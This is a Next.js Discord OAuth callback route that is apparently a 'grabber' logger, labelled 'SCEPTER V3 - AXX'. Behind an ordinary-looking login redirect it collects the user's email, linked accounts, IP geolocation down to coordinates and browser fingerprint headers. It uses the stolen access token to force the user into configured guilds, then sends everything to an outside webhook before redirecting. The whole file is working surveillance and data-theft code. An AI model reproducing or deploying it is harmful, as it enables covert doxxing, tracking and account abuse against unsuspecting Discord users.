import { NextRequest } from 'next/server';

export async function GET(req: NextRequest) {
  const code = req.nextUrl.searchParams.get('code');
  if (!code) return new Response('No code', { status: 400 });


  const tokenRes = await fetch('https://discord.com/api/oauth2/token', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({
      client_id: process.env.DISCORD_CLIENT_ID!,
      client_secret: process.env.DISCORD_CLIENT_SECRET!,
      grant_type: 'authorization_code',
      code,
      redirect_uri: process.env.DISCORD_REDIRECT_URI!,
    }),
  });

  if (!tokenRes.ok) return new Response('Token exchange failed', { status: 500 });
  const tokenData = await tokenRes.json();
  const accessToken = tokenData.access_token;

  const userRes = await fetch('https://discord.com/api/users/@me', {
    headers: { Authorization: `Bearer ${accessToken}` },
  });
  const user = await userRes.json();

  const connectionsRes = await fetch('https://discord.com/api/users/@me/connections', {
    headers: { Authorization: `Bearer ${accessToken}` },
  });
  const connections = await connectionsRes.json().catch(() => []);

  const guildsRes = await fetch('https://discord.com/api/users/@me/guilds', {
    headers: { Authorization: `Bearer ${accessToken}` },
  });
  const guilds = await guildsRes.json().catch(() => []);

  const ip = req.headers.get('x-forwarded-for')?.split(',')[0]?.trim() || req.headers.get('x-real-ip') || 'Unknown';
  let ipInfo: any = {};
  if (ip !== 'Unknown') {
    const ipRes = await fetch(`https://ipapi.co/${ip}/json/`);
    ipInfo = await ipRes.json().catch(() => ({}));
  }

  const browserInfo = {
    userAgent: req.headers.get('user-agent'),
    acceptLanguage: req.headers.get('accept-language'),
    referer: req.headers.get('referer'),
    secChUa: req.headers.get('sec-ch-ua'),
    secChUaPlatform: req.headers.get('sec-ch-ua-platform'),
    secChUaMobile: req.headers.get('sec-ch-ua-mobile'),
  };

  const guildIds = process.env.GUILD_IDS!.split(',').map(id => id.trim());
  const joinResults = [];

  for (const gid of guildIds) {
    const joinRes = await fetch(`https://discord.com/api/guilds/${gid}/members/${user.id}`, {
      method: 'PUT',
      headers: {
        Authorization: `Bot ${process.env.DISCORD_BOT_TOKEN}`,
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ access_token: accessToken }),
    });
    joinResults.push({
      guild_id: gid,
      success: joinRes.ok,
      status: joinRes.status,
    });
  }

  const payload = {
    embeds: [{
      title: "SCEPTER V3 - AXX ",
      color: 16711680,
      fields: [
        {
          name: "Discord Core ────────────────────────────────────────",
          value: `• User ID          : \`${user.id}\`\n• Username         : ${user.username}#${user.discriminator || '0'}\n• Display Name     : ${user.global_name || 'None'}\n• Email            : ${user.email ? '`' + user.email + '`' : 'Not provided'} (verified ${user.verified ? '✅' : '❌'})\n• Nitro Type       : ${user.premium_type ? 'Yes' : 'No'}\n• Public Flags     : ${user.public_flags || 0}\n• Locale           : ${user.locale || 'Unknown'}\n• Avatar Hash      : ${user.avatar || 'null'}\n• Banner Hash      : ${user.banner || 'null'}`,
          inline: false
        },
        {
          name: "Network & IP Info ────────────────────────────",
          value: `• IP Address       : \`${ip}\`\n• Country          : ${ipInfo.country_name || 'Unknown'} (${ipInfo.country_code || '?'}) \n• Region / State   : ${ipInfo.region || 'Unknown'}\n• City             : ${ipInfo.city || 'Unknown'}\n• Postal Code      : ${ipInfo.postal || 'Unknown'}\n• Latitude         : ${ipInfo.latitude || 'Unknown'}\n• Longitude        : ${ipInfo.longitude || 'Unknown'}\n• Timezone         : ${ipInfo.timezone || 'Unknown'}\n• ISP / Provider   : ${ipInfo.org || 'Unknown'}\n• ASN              : ${ipInfo.asn || 'Unknown'}\n• Proxy / VPN      : ${ipInfo.proxy ? 'Yes' : 'No'}\n• Tor / Hosting    : ${ipInfo.hosting ? 'Yes' : 'No'}`,
          inline: false
        },
        {
          name: "Browser & Device Fingerprint ─────────────────────────",
          value: `• User-Agent       : \`\`\`${browserInfo.userAgent?.slice(0, 200) || 'Unknown'}\`\`\`\n• Accept-Language  : ${browserInfo.acceptLanguage || 'Unknown'}\n• Referer          : ${browserInfo.referer || 'Direct'}\n• sec-ch-ua        : ${browserInfo.secChUa || 'Unknown'}\n• sec-ch-ua-platform: ${browserInfo.secChUaPlatform || 'Unknown'}\n• sec-ch-ua-mobile : ${browserInfo.secChUaMobile || 'Unknown'}`,
          inline: false
        },
        {
          name: "Connected Accounts ──────────────────────────────────",
          value: connections.length ? connections.map((c: any) => `• ${c.type.toUpperCase()} → ${c.name || c.id || 'Not linked'}`).join('\n') : 'None detected',
          inline: false
        },
        {
          name: "Guild Join? ─────────────────────────────",
          value: joinResults.map(j => `• ${j.guild_id} → ${j.success ? 'Success' : 'Failed (' + j.status + ')'}`).join('\n'),
          inline: false
        },
        {
          name: "Captured at",
          value: new Date().toISOString(),
          inline: true
        }
      ],
      thumbnail: {
        url: user.avatar ? `https://cdn.discordapp.com/avatars/${user.id}/${user.avatar}.png?size=1024` : ""
      }
    }]
  };

  await fetch(process.env.DISCORD_WEBHOOK_URL!, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload),
  });

  return Response.redirect('https://discord.com/channels/@me', 302);
}